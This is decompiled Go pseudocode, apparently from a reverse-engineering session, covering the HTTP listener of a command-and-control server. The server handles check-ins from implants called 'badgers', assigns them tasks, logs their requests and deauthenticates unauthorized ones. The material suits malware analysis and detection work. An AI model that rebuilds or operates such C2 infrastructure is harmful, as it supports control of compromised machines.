              *runtime.gcWriteBarrier1() = v122;
            }
            v121[1] = &unk_B2D6C0;
            v348 = runtime.makemap_small(v121);
            v358 = runtime.makemap_small(v348);
            v123 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v348, *v360, v360[1]);
            *v123 = &`RTYPE_map[string]interface {}`;
            if ( dword_B89DB0 != 0 )
            {
              v125 = runtime.gcWriteBarrier2();
              v124 = v358;
              *v125 = (void *)v358;
              v125[1] = (void *)v123[1];
            }
            else
            {
              v124 = v358;
            }
            v123[1] = v124;
            v126 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v348, *v360, v360[1]);
            if ( (RTYPE *)*v126 != &`RTYPE_map[string]interface {}` )
              runtime.panicdottypeE(*v126, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
            v357 = v126[1];
            v127 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v360, v360[1]);
            if ( (RTYPE *)*v127 != &`RTYPE_map[string]interface {}` )
              runtime.panicdottypeE(*v127, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
            v128 = v127[1];
            memset(v382, 0, sizeof(v382));
            v129 = runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v128, v382);
            while ( v382[0] != 0 )
            {
              v238 = *(_QWORD *)v382[1];
              v131 = *(_QWORD *)v382[0];
              v132 = *(_QWORD *)(v382[0] + 8LL);
              v297 = *(void **)(v382[1] + 8LL);
              v133 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v357, v131, v132);
              *v133 = v238;
              if ( dword_B89DB0 != 0 )
              {
                v135 = runtime.gcWriteBarrier2();
                v134 = v297;
                *v135 = v297;
                v135[1] = (void *)v133[1];
              }
              else
              {
                v134 = v297;
              }
              v133[1] = v134;
              v129 = runtime.mapiternext(v382);
            }
            v343 = runtime.makemap_small(v129);
            v136 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v343, "access", 6);
            *v136 = &RTYPE_bool;
            if ( dword_B89DB0 != 0 )
            {
              v137 = (void *)v136[1];
              *runtime.gcWriteBarrier1() = v137;
            }
            v136[1] = &unk_B2D6C8;
            v138 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v343, "status", 6);
            *v138 = &RTYPE_bool;
            if ( dword_B89DB0 != 0 )
            {
              v139 = (void *)v138[1];
              *runtime.gcWriteBarrier1() = v139;
            }
            v138[1] = &unk_B2D6C8;
            v140 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v343, "task", 4);
            *v140 = &RTYPE_int;
            if ( dword_B89DB0 != 0 )
            {
              v141 = (void *)v140[1];
              *runtime.gcWriteBarrier1() = v141;
            }
            v140[1] = &unk_910AF0;
            v142 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v343, "badgers", 7);
            *v142 = &`RTYPE_map[string]interface {}`;
            if ( dword_B89DB0 != 0 )
            {
              v144 = runtime.gcWriteBarrier2();
              v143 = v348;
              *v144 = (void *)v348;
              v144[1] = (void *)v142[1];
            }
            else
            {
              v143 = v348;
            }
            v142[1] = v143;
            v145 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, *v360, v360[1]);
            if ( (RTYPE *)*v145 != &`RTYPE_map[string]interface {}` )
              runtime.panicdottypeE(*v145, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
            v146 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v145[1], "b_h_name", 8);
            if ( (RTYPE *)*v146 != &RTYPE_string )
              runtime.panicdottypeE(*v146, &RTYPE_string, &`RTYPE_interface {}`);
            v147 = (__int64 *)v146[1];
            v335 = *v147;
            v268 = v147[1];
            v148 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
            if ( v148 != 0 )
              `sync.(*Mutex).unlockSlow`(&stru_B898E8, v148);
            v392 = ($EC4A0B44E2F7C01C4D169825565CBC7B *)runtime.newobject(&RTYPE_$EC4A0B44E2F7C01C4D169825565CBC7B);
            v392->.F = (uintptr)`main.(*c2_arghandler).http_request_handler.func8`;
            if ( dword_B89DB0 != 0 )
            {
              v150 = runtime.gcWriteBarrier1();
              v149 = (void *)v343;
              *v150 = (void *)v343;
            }
            else
            {
              v149 = (void *)v343;
            }
            v392->.autotmp_284 = v149;
            runtime.newproc(v392);
            if ( v246 == 3 )
            {
              v432 = main.process_badger_checkin(
                       (__int64)v385,
                       v360,
                       v232,
                       v233,
                       v363,
                       v282,
                       (__int64)data,
                       v283,
                       v151,
                       v335,
                       v268);
              v270 = v432._1;
              v336 = v432._0;
              v327 = (*((__int64 (__golang **)(void *))v404.tab + 3))(v404.data);
              v433 = `net/textproto.CanonicalMIMEHeaderKey`("Content-Type", 12);
              data = (uint8 *)v433._0;
              v284 = v433._1;
              v393 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
              v356 = (string *)v393;
              (*v393)[0].len = 9;
              (*v393)[0].str = (uint8 *)"text/html";
              v152 = (void **)runtime.mapassign_faststr(&`RTYPE_net/textproto.MIMEHeader`, v327, data, v284);
              v152[1] = &unk_1;
              v152[2] = &unk_1;
              if ( dword_B89DB0 != 0 )
              {
                v154 = runtime.gcWriteBarrier2();
                v153 = v356;
                *v154 = v356;
                v154[1] = *v152;
              }
              else
              {
                v153 = v356;
              }
              *v152 = v153;
              if ( v273 != nullptr )
              {
                if ( v273 != &`RTYPE_map[string]interface {}` )
                  runtime.panicdottypeE(v273, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
                memset(v382, 0, sizeof(v382));
                runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v339, v382);
                while ( v382[0] != 0 )
                {
                  v258 = *(RTYPE **)v382[1];
                  v174 = *((__int64 (__golang **)(void *))v404.tab + 3);
                  v318 = *(uint8 ***)(v382[1] + 8LL);
                  v322 = *(_QWORD *)v382[0];
                  v262 = *(_QWORD *)(v382[0] + 8LL);
                  v175 = v174(v404.data);
                  if ( v258 != &RTYPE_string )
                    runtime.panicdottypeE(v258, &RTYPE_string, &`RTYPE_interface {}`);
                  v326 = v175;
                  v235 = (__int64)v318[1];
                  v294 = *v318;
                  v438 = `net/textproto.CanonicalMIMEHeaderKey`(v322, v262);
                  data = (uint8 *)v438._0;
                  v284 = v438._1;
                  v398 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
                  (*v398)[0].len = v235;
                  if ( dword_B89DB0 != 0 )
                  {
                    v177 = runtime.gcWriteBarrier1();
                    v176 = v294;
                    *v177 = v294;
                  }
                  else
                  {
                    v176 = v294;
                  }
                  v352 = (string *)v398;
                  (*v398)[0].str = v176;
                  v178 = (void **)runtime.mapassign_faststr(&`RTYPE_net/textproto.MIMEHeader`, v326, data, v284);
                  v178[1] = &unk_1;
                  v178[2] = &unk_1;
                  if ( dword_B89DB0 != 0 )
                  {
                    v180 = runtime.gcWriteBarrier2();
                    v179 = v352;
                    *v180 = v352;
                    v180[1] = *v178;
                  }
                  else
                  {
                    v179 = v352;
                  }
                  *v178 = v179;
                  runtime.mapiternext(v382);
                }
              }
              if ( v270 != 0 )
                runtime.concatstring3(v285, v340, v274, v336, v270, v342, v276);
              v456 = runtime.stringtoslicebyte(0);
              v460 = ((_3__QWORDs (__golang *)(void *, _QWORD, _QWORD, _QWORD))*((_QWORD *)v404.tab + 4))(
                       v404.data,
                       v456._0,
                       v456._1,
                       v456._2);
              if ( v460._1 != 0 )
              {
                v445 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v460._1 + 24LL))(v460._2);
                v366 = 0;
                v171 = runtime.convTstring(v445._0, v445._1);
                *(_QWORD *)&v366 = &RTYPE_string;
                *((_QWORD *)&v366 + 1) = v171;
                v437 = fmt.Sprintf("Websocket error: %s", 19, &v366, 1, 1);
                v284 = v437._1;
                data = (uint8 *)v437._0;
                v397 = (`struct { F uintptr; .autotmp_285 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_285 string }`);
                v397->.F = (uintptr)`main.(*c2_arghandler).http_request_handler.func9`;
                v397->.autotmp_285.len = v284;
                if ( dword_B89DB0 != 0 )
                {
                  v173 = runtime.gcWriteBarrier1();
                  v172 = data;
                  *v173 = data;
                }
                else
                {
                  v172 = data;
                }
                v397->.autotmp_285.str = v172;
                runtime.newproc(v397);
              }
            }
            else
            {
              v271 = *((_QWORD *)&v371 + 1);
              v337 = v371;
              v267 = *((_QWORD *)&v372 + 1);
              v334 = v372;
              v266 = *((_QWORD *)&v373 + 1);
              v333 = v373;
              v311 = runtime.makemap_small(v371);
              v155 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v311, "info", 4);
              *v155 = &RTYPE_string;
              if ( dword_B89DB0 != 0 )
              {
                v156 = (void *)v155[1];
                *runtime.gcWriteBarrier1() = v156;
              }
              v155[1] = &off_910EF0;
              v455 = `encoding/json.Marshal`(&`RTYPE_map[string]interface {}`, v311);
              v315 = v455._0;
              v254 = v455._1;
              v255 = v455._2;
              v325 = (*((__int64 (__golang **)(void *))v404.tab + 3))(v404.data);
              v434 = `net/textproto.CanonicalMIMEHeaderKey`("Content-Type", 12);
              data = (uint8 *)v434._0;
              v284 = v434._1;
              v394 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
              v355 = (string *)v394;
              (*v394)[0].len = 16;
              (*v394)[0].str = (uint8 *)"application/json";
              v157 = (void **)runtime.mapassign_faststr(&`RTYPE_net/textproto.MIMEHeader`, v325, data, v284);
              v157[1] = &unk_1;
              v157[2] = &unk_1;
              if ( dword_B89DB0 != 0 )
              {
                v159 = runtime.gcWriteBarrier2();
                v158 = v355;
                *v159 = v355;
                v159[1] = *v157;
              }
              else
              {
                v158 = v355;
              }
              *v157 = v158;
              if ( v273 != nullptr )
              {
                if ( v273 != &`RTYPE_map[string]interface {}` )
                  runtime.panicdottypeE(v273, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
                memset(v382, 0, sizeof(v382));
                runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v339, v382);
                while ( v382[0] != 0 )
                {
                  v257 = *(RTYPE **)v382[1];
                  v164 = *((__int64 (__golang **)(void *))v404.tab + 3);
                  v317 = *(uint8 ***)(v382[1] + 8LL);
                  v321 = *(_QWORD *)v382[0];
                  v261 = *(_QWORD *)(v382[0] + 8LL);
                  v165 = v164(v404.data);
                  if ( v257 != &RTYPE_string )
                    runtime.panicdottypeE(v257, &RTYPE_string, &`RTYPE_interface {}`);
                  v354 = v165;
                  v234 = (__int64)v317[1];
                  v293 = *v317;
                  v436 = `net/textproto.CanonicalMIMEHeaderKey`(v321, v261);
                  data = (uint8 *)v436._0;
                  v284 = v436._1;
                  v396 = (`[1]string` *)runtime.newobject(&`RTYPE_[1]string`);
                  (*v396)[0].len = v234;
                  if ( dword_B89DB0 != 0 )
                  {
                    v167 = runtime.gcWriteBarrier1();
                    v166 = v293;
                    *v167 = v293;
                  }
                  else
                  {
                    v166 = v293;
                  }
                  v353 = (string *)v396;
                  (*v396)[0].str = v166;
                  v168 = (void **)runtime.mapassign_faststr(&`RTYPE_net/textproto.MIMEHeader`, v354, data, v284);
                  v168[1] = &unk_1;
                  v168[2] = &unk_1;
                  if ( dword_B89DB0 != 0 )
                  {
                    v170 = runtime.gcWriteBarrier2();
                    v169 = v353;
                    *v170 = v353;
                    v170[1] = *v168;
                  }
                  else
                  {
                    v169 = v353;
                  }
                  *v168 = v169;
                  runtime.mapiternext(v382);
                }
              }
              v459 = ((_3__QWORDs (__golang *)(void *, __int64, __int64, __int64))*((_QWORD *)v404.tab + 4))(
                       v404.data,
                       v315,
                       v254,
                       v255);
              if ( v459._1 != 0 )
              {
                v444 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v459._1 + 24LL))(v459._2);
                v366 = 0;
                v161 = runtime.convTstring(v444._0, v444._1);
                *(_QWORD *)&v366 = &RTYPE_string;
                *((_QWORD *)&v366 + 1) = v161;
                v435 = fmt.Sprintf("Websocket error: %s", 19, &v366, 1, 1);
                v284 = v435._1;
                data = (uint8 *)v435._0;
                v395 = (`struct { F uintptr; .autotmp_286 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_286 string }`);
                v395->.F = (uintptr)`main.(*c2_arghandler).http_request_handler.func10`;
                v395->.autotmp_286.len = v284;
                if ( dword_B89DB0 != 0 )
                {
                  v163 = runtime.gcWriteBarrier1();
                  v162 = data;
                  *v163 = data;
                }
                else
                {
                  v162 = data;
                }
                v395->.autotmp_286.str = v162;
                runtime.newproc(v395);
              }
              main.write_download_buffer(*v360, v360[1], v337, v271, v334, v267, v333, v266, v160, v335, v268);
            }
            return;
          }
          v105 = v360;
          v104 = v232;
        }
      }
      else
      {
        v105 = v360;
        v104 = v232;
      }
      v366 = 0;
      v130 = runtime.convTslice(v105, v104, v233);
      *(_QWORD *)&v366 = &`RTYPE_[]string`;
      *((_QWORD *)&v366 + 1) = v130;
      v431 = fmt.Sprintf("Access denied (badger): %s", 26, &v366, 1, 1);
      main.deauth_badger_handler(v404.tab, v404.data, v387, v431._0, v431._1, 0);
      goto LABEL_200;
    default:
      goto LABEL_200;
  }
}


/* ---- main.(*c2_arghandler).http_request_handler.func1  @ ./brute_listener_api.go:1749  ---- */


/* ---- main.(*c2_arghandler).http_request_handler.func2  @ ./brute_listener_api.go:1765  ---- */
// main.(*c2_arghandler).http_request_handler.func2
__int64 __golang `main.(*c2_arghandler).http_request_handler.func2`(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Stage zero authenticated", 24);
}


/* ---- main.(*c2_arghandler).http_request_handler.func3  @ ./brute_listener_api.go:1794  ---- */


/* ---- main.(*c2_arghandler).http_request_handler.func4  @ ./brute_listener_api.go:1827  ---- */


/* ---- main.(*c2_arghandler).http_request_handler.func5  @ ./brute_listener_api.go:1832  ---- */


/* ---- main.(*c2_arghandler).http_request_handler.func6  @ ./brute_listener_api.go:1835  ---- */
// main.(*c2_arghandler).http_request_handler.func6
__int64 __golang `main.(*c2_arghandler).http_request_handler.func6`(__int64 a1)
{
  __int64 v1; // r14
  char **v2; // r12
  __int64 v4; // [rsp-18h] [rbp-18h] BYREF
  _UNKNOWN *retaddr; // [rsp+0h] [rbp+0h] BYREF
  char v6; // [rsp+8h] [rbp+8h] BYREF

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v2 = *(char ***)(v1 + 32);
  if ( v2 != nullptr && *v2 == &v6 )
    *v2 = (char *)&v4;
  return main.verbosity_logger((__int64)"Error building stage", 20);
}


/* ---- main.(*c2_arghandler).http_request_handler.func7  @ ./brute_listener_api.go:1840  ---- */


/* ---- main.(*c2_arghandler).http_request_handler.func8  @ ./brute_listener_api.go:1885  ---- */


/* ---- main.(*c2_arghandler).http_request_handler.func9  @ ./brute_listener_api.go:1904  ---- */


/* ---- main.(*c2_arghandler).http_request_handler.func10  @ ./brute_listener_api.go:1922  ---- */


/* ---- main.deauth_badger_handler  @ ./brute_listener_api.go:1940  ---- */
// main.deauth_badger_handler
__int64 __golang main.deauth_badger_handler(__int64 a1, __int64 a2, _QWORD *a3, __int64 a4, __int64 a5, char a6)
{
  __int64 v6; // r14
  __int64 v7; // rax
  __int64 v8; // rax
  __int64 v9; // rax
  __int64 v10; // rax
  __int64 v11; // r9
  __int64 v12; // r9
  __int64 v13; // r9
  __int64 v14; // rax
  __int64 v15; // r8
  __int64 v16; // rax
  __int64 i; // rcx
  __int64 v18; // rax
  __int64 v19; // rbx
  __int64 v20; // rax
  __int64 v21; // rax
  __int64 v22; // rax
  __int64 v23; // rax
  __int64 v24; // rdx
  uint8 *str; // rdi
  signed __int32 v26; // r9d
  __int64 v27; // rax
  uint8 *v28; // rcx
  void **v29; // r11
  __int64 v30; // rax
  void **v31; // r11
  _QWORD *v32; // rax
  void *v33; // rdx
  _QWORD *v34; // rax
  void *v35; // rdx
  _QWORD *v36; // rax
  void *v37; // rcx
  _QWORD *v38; // rax
  __int64 v39; // rcx
  void **v40; // r11
  __int64 v41; // rbx
  void *v42; // rcx
  void **v43; // r11
  __int64 v45; // rax
  __int64 v46; // rbx
  __int64 v47; // [rsp+58h] [rbp-1E0h]
  __int64 v48; // [rsp+60h] [rbp-1D8h]
  __int64 v49; // [rsp+70h] [rbp-1C8h]
  __int64 v50; // [rsp+70h] [rbp-1C8h]
  __int64 v51; // [rsp+90h] [rbp-1A8h] BYREF
  char v52[32]; // [rsp+98h] [rbp-1A0h] BYREF
  __int64 v53; // [rsp+B8h] [rbp-180h]
  uint8 *v54; // [rsp+C0h] [rbp-178h]
  __int64 v55; // [rsp+C8h] [rbp-170h]
  __int64 v56; // [rsp+D0h] [rbp-168h]
  void *v57; // [rsp+D8h] [rbp-160h]
  __int64 v58; // [rsp+E0h] [rbp-158h]
  __int64 v59; // [rsp+E8h] [rbp-150h]
  __int64 v60; // [rsp+F0h] [rbp-148h]
  uint8 *v61; // [rsp+F8h] [rbp-140h]
  __int128 v62; // [rsp+100h] [rbp-138h] BYREF
  __int128 v63; // [rsp+110h] [rbp-128h] BYREF
  __int128 v64; // [rsp+120h] [rbp-118h] BYREF
  __int128 v65; // [rsp+130h] [rbp-108h] BYREF
  __int128 v66; // [rsp+140h] [rbp-F8h]
  _QWORD v67[12]; // [rsp+150h] [rbp-E8h] BYREF
  _2__QWORDs v68[8]; // [rsp+1B0h] [rbp-88h] BYREF
  __int64 v69; // [rsp+240h] [rbp+8h]
  __int64 v70; // [rsp+240h] [rbp+8h]
  __int64 v71; // [rsp+248h] [rbp+10h]
  __int64 v72; // [rsp+248h] [rbp+10h]
  _QWORD *v73; // [rsp+250h] [rbp+18h]
  _QWORD *v74; // [rsp+250h] [rbp+18h]
  __int64 v75; // [rsp+258h] [rbp+20h]
  __int64 v76; // [rsp+258h] [rbp+20h]
  __int64 v77; // [rsp+260h] [rbp+28h]
  __int64 v78; // [rsp+260h] [rbp+28h]
  char v79; // [rsp+268h] [rbp+30h]
  char v80; // [rsp+268h] [rbp+30h]
  `struct { F uintptr; .autotmp_25 string }` *`p_struct { F uintptr; .autotmp_25 string }`; // 0:rax.8
  $9EF135288FA6F8FE276C01F38990CE91 *v82; // 0:rax.8
  _2__QWORDs v83; // 0:kr00_16.16
  _2__QWORDs v84; // 0:kr10_16.16
  _2__QWORDs v85; // 0:kr20_16.16
  _2__QWORDs v86; // 0:kr30_16.16
  _2__QWORDs v87; // 0:kr40_16.16
  string v88; // 0:kr50_16.16
  _2__QWORDs v89; // 0:kr80_16.16
  _2__QWORDs v90; // 0:kr90_16.16
  string v91; // 0:krA0_16.16
  _2__QWORDs v92; // 0:krB0_16.16
  _2__QWORDs v93; // 0:krC0_16.16
  _2__QWORDs v94; // 0:krD0_16.16
  _2__QWORDs v95; // 0:krE0_16.16
  _2__QWORDs v96; // 0:krF0_16.16
  string v97; // 0:kr120_16.16
  _2__QWORDs v98; // 0:kr130_16.16
  _2__QWORDs v99; // 0:kr140_16.16
  _2__QWORDs v100; // 0:kr150_16.16
  _2__QWORDs v101; // 0:kr160_16.16
  _2__QWORDs v102; // 0:kr170_16.16
  _2__QWORDs v103; // 0:kr1A0_16.16
  _2__QWORDs v104; // 0:kr1B0_16.16
  _2__QWORDs v105; // 0:kr1E0_16.16
  _3__QWORDs v106; // 0:kr180_24.24
  _3__QWORDs v107; // 0:kr1C0_24.24
  string v108; // 0:rbx.8,8:rcx.8
  time.Time v109; // 0:rax.8,8:rbx.8,16:rcx.8
  time.Time v110; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v51 <= *(_QWORD *)(v6 + 16) )
  {
    v70 = a1;
    v72 = a2;
    v74 = a3;
    v76 = a4;
    v78 = a5;
    v80 = a6;
    runtime.morestack_noctxt(a1);
    a1 = v70;
    a2 = v72;
    a3 = v74;
    a4 = v76;
    a5 = v78;
    a6 = v80;
  }
  v73 = a3;
  v79 = a6;
  v77 = a5;
  v75 = a4;
  v69 = a1;
  v71 = a2;
  v83 = runtime.concatstring2(v52, a4, a5, unk_90EFF0, 1);
  v56 = v83._0;
  v64 = 0;
  v7 = runtime.convTstring(*v73, v73[1]);
  *(_QWORD *)&v64 = &RTYPE_string;
  *((_QWORD *)&v64 + 1) = v7;
  v84 = fmt.Sprintf("[+] Verb: %s\n", 13, &v64, 1, 1);
  v61 = (uint8 *)v84._0;
  v51 = v84._1;
  v63 = 0;
  v8 = runtime.convTstring(v73[22], v73[23]);
  *(_QWORD *)&v63 = &RTYPE_string;
  *((_QWORD *)&v63 + 1) = v8;
  v85 = fmt.Sprintf("[+] Remote Address: %s\n", 23, &v63, 1, 1);
  v60 = v85._0;
  v62 = 0;
  v9 = runtime.convTstring(v73[24], v73[25]);
  *(_QWORD *)&v62 = &RTYPE_string;
  *((_QWORD *)&v62 + 1) = v9;
  v86 = fmt.Sprintf("[+] Request URI: %s\n", 20, &v62, 1, 1);
  v87 = runtime.concatstring4(0, v56, v83._1, v61, v51, v60, v85._1, v86._0, v86._1);
  v56 = v87._0;
  v109 = (time.Time)time.Now(v87._0);
  v88 = time.Time.String(v109);
  v62 = 0;
  v10 = runtime.convTstring(v88.str, v88.len);
  *(_QWORD *)&v62 = &RTYPE_string;
  *((_QWORD *)&v62 + 1) = v10;
  v89 = fmt.Sprintf("[t] %s\n", 7, &v62, 1, 1);
  memset(v68, 0, sizeof(v68));
  v68[0] = v89;
  v68[1]._0 = "[r] ";
  v68[1]._1 = 4;
  v11 = v73[23];
  v68[2]._0 = v73[22];
  v68[2]._1 = v11;
  v68[3]._0 = " => ";
  v68[3]._1 = 4;
  v12 = v73[1];
  v68[4]._0 = *v73;
  v68[4]._1 = v12;
  v68[5]._0 = &unk_910A68;
  v68[5]._1 = 1;
  v13 = v73[25];
  v68[6]._0 = v73[24];
  v68[6]._1 = v13;
  v68[7]._0 = unk_90EFF0;
  v68[7]._1 = 1;
  v90 = runtime.concatstrings(0, v68, 8, 8);
  v57 = (void *)v90._0;
  v108.len = 10;
  v108.str = (uint8 *)"User-Agent";
  v91 = `net/textproto.MIMEHeader.Get`((`net/textproto.MIMEHeader`)v73[7], v108);
  v62 = 0;
  v14 = runtime.convTstring(v91.str, v91.len);
  *(_QWORD *)&v62 = &RTYPE_string;
  *((_QWORD *)&v62 + 1) = v14;
  v92 = fmt.Sprintf("[u] %s\n", 7, &v62, 1, 1);
  v93 = runtime.concatstring2(0, v57, v90._1, v92._0, v92._1);
  v94 = runtime.concatstring4(0, v93._0, v93._1, "[!] ", 4, v75, v77, unk_90EFF0, 1);
  v57 = (void *)v94._0;
  v15 = v73[7];
  memset(v67, 0, sizeof(v67));
  runtime.mapiterinit(&`RTYPE_net/http.Header`, v15, v67);
  v16 = v87._1;
  for ( i = v56; ; i = v56 )
  {
    v56 = i;
    v49 = v16;
    if ( v67[0] == 0 )
      break;
    v18 = *(_QWORD *)v67[0];
    v53 = *(_QWORD *)v67[1];
    v47 = *(_QWORD *)(v67[1] + 8LL);
    v19 = *(_QWORD *)(v67[0] + 8LL);
    v48 = *(_QWORD *)(v67[1] + 16LL);
    v65 = 0;
    v66 = 0;
    v20 = runtime.convTstring(v18, v19);
    *(_QWORD *)&v65 = &RTYPE_string;
    *((_QWORD *)&v65 + 1) = v20;
    v21 = runtime.convTslice(v53, v47, v48);
    *(_QWORD *)&v66 = &`RTYPE_[]string`;
    *((_QWORD *)&v66 + 1) = v21;
    v95 = fmt.Sprintf("[+] %s: %s\n", 11, &v65, 2, 2);
    v96 = runtime.concatstring2(0, v56, v49, v95._0, v95._1);
    v56 = v96._0;
    runtime.mapiternext(v67);
    v16 = v96._1;
  }
  v110 = (time.Time)time.Now(v16);
  v97 = time.Time.String(v110);
  v62 = 0;
  v22 = runtime.convTstring(v97.str, v97.len);
  *(_QWORD *)&v62 = &RTYPE_string;
  *((_QWORD *)&v62 + 1) = v22;
  v98 = fmt.Sprintf("[+] Time: %s\n", 13, &v62, 1, 1);
  v61 = (uint8 *)v98._0;
  v51 = v98._1;
  v63 = 0;
  v23 = runtime.convTstring(v73[3], v73[4]);
  *(_QWORD *)&v63 = &RTYPE_string;
  *((_QWORD *)&v63 + 1) = v23;
  v99 = fmt.Sprintf("[+] Protocol: %s\n", 17, &v63, 1, 1);
  v100 = runtime.concatstring3(0, v56, v49, v61, v51, v99._0, v99._1);
  v45 = v100._0;
  v46 = v100._1;
  if ( v73[1] == 3 && *(_WORD *)*v73 == 17735 && *(_BYTE *)(*v73 + 2LL) == 84 )
  {
    v59 = v100._0;
    v63 = 0;
    v24 = v73[18];
    *(_QWORD *)&v63 = &`RTYPE_net/url.Values`;
    *((_QWORD *)&v63 + 1) = v24;
    v101 = fmt.Sprintf("[+] Get Form: %s\n", 17, &v63, 1, 1);
    v102 = runtime.concatstring2(0, v59, v100._1, v101._0, v101._1);
    v45 = v102._0;
    v46 = v102._1;
  }
  if ( v79 == 0 )
  {
    v50 = v46;
    v56 = v45;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    str = sPageNotFound.str;
    v26 = __sync_fetch_and_add((volatile signed __int32 *)&stru_B898E8, 0xFFFFFFFF);
    if ( v26 != 1 )
    {
      v54 = str;
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, (unsigned int)(v26 - 1));
    }
    v106 = runtime.stringtoslicebyte(0);
    v107 = ((_3__QWORDs (__golang *)(__int64, _QWORD, _QWORD, _QWORD))*(_QWORD *)(v69 + 32))(
             v71,
             v106._0,
             v106._1,
             v106._2);
    if ( v107._1 != 0 )
    {
      v105 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(v107._1 + 24LL))(v107._2);
      v63 = 0;
      v27 = runtime.convTstring(v105._0, v105._1);
      *(_QWORD *)&v63 = &RTYPE_string;
      *((_QWORD *)&v63 + 1) = v27;
      v103 = fmt.Sprintf("Websocket error: %s", 19, &v63, 1, 1);
      v51 = v103._1;
      v61 = (uint8 *)v103._0;
      `p_struct { F uintptr; .autotmp_25 string }` = (`struct { F uintptr; .autotmp_25 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_25 string }`);
      `p_struct { F uintptr; .autotmp_25 string }`->.F = (uintptr)main.deauth_badger_handler.func1;
      `p_struct { F uintptr; .autotmp_25 string }`->.autotmp_25.len = v51;
      if ( dword_B89DB0 != 0 )
      {
        v29 = runtime.gcWriteBarrier1();
        v28 = v61;
        *v29 = v61;
      }
      else
      {
        v28 = v61;
      }
      `p_struct { F uintptr; .autotmp_25 string }`->.autotmp_25.str = v28;
      runtime.newproc(`p_struct { F uintptr; .autotmp_25 string }`);
    }
    v45 = v56;
    v46 = v50;
  }
  v104 = runtime.concatstring2(
           0,
           v45,
           v46,
           "---------------------------------------------------------------------------------->\n",
           84);
  main.badger_logger(v104._0, v104._1, "deauth", 6, 1);
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  qword_B59778 = v94._1;
  if ( dword_B89DB0 != 0 )
  {
    v31 = runtime.gcWriteBarrier2();
    v30 = (__int64)v57;
    *v31 = v57;
    v31[1] = (void *)qword_B59770;
  }
  else
  {
    v30 = (__int64)v57;
  }
  qword_B59770 = v30;
  v55 = runtime.makemap_small(v30);
  v32 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v55, "access", 6);
  *v32 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v33 = (void *)v32[1];
    *runtime.gcWriteBarrier1() = v33;
  }
  v32[1] = &unk_B2D6C8;
  v34 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v55, "status", 6);
  *v34 = &RTYPE_bool;
  if ( dword_B89DB0 != 0 )
  {
    v35 = (void *)v34[1];
    *runtime.gcWriteBarrier1() = v35;
  }
  v34[1] = &unk_B2D6C8;
  v36 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v55, "task", 4);
  *v36 = &RTYPE_int;
  if ( dword_B89DB0 != 0 )
  {
    v37 = (void *)v36[1];
    *runtime.gcWriteBarrier1() = v37;
  }
  v36[1] = &unk_910A60;
  v58 = runtime.convTstring(qword_B59770, qword_B59778);
  v38 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v55, "deauth", 6);
  *v38 = &RTYPE_string;
  if ( dword_B89DB0 != 0 )
  {
    v40 = runtime.gcWriteBarrier2();
    v39 = v58;
    *v40 = (void *)v58;
    v40[1] = (void *)v38[1];
  }
  else
  {
    v39 = v58;
  }
  v38[1] = v39;
  v41 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v41 != 0 )
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v41);
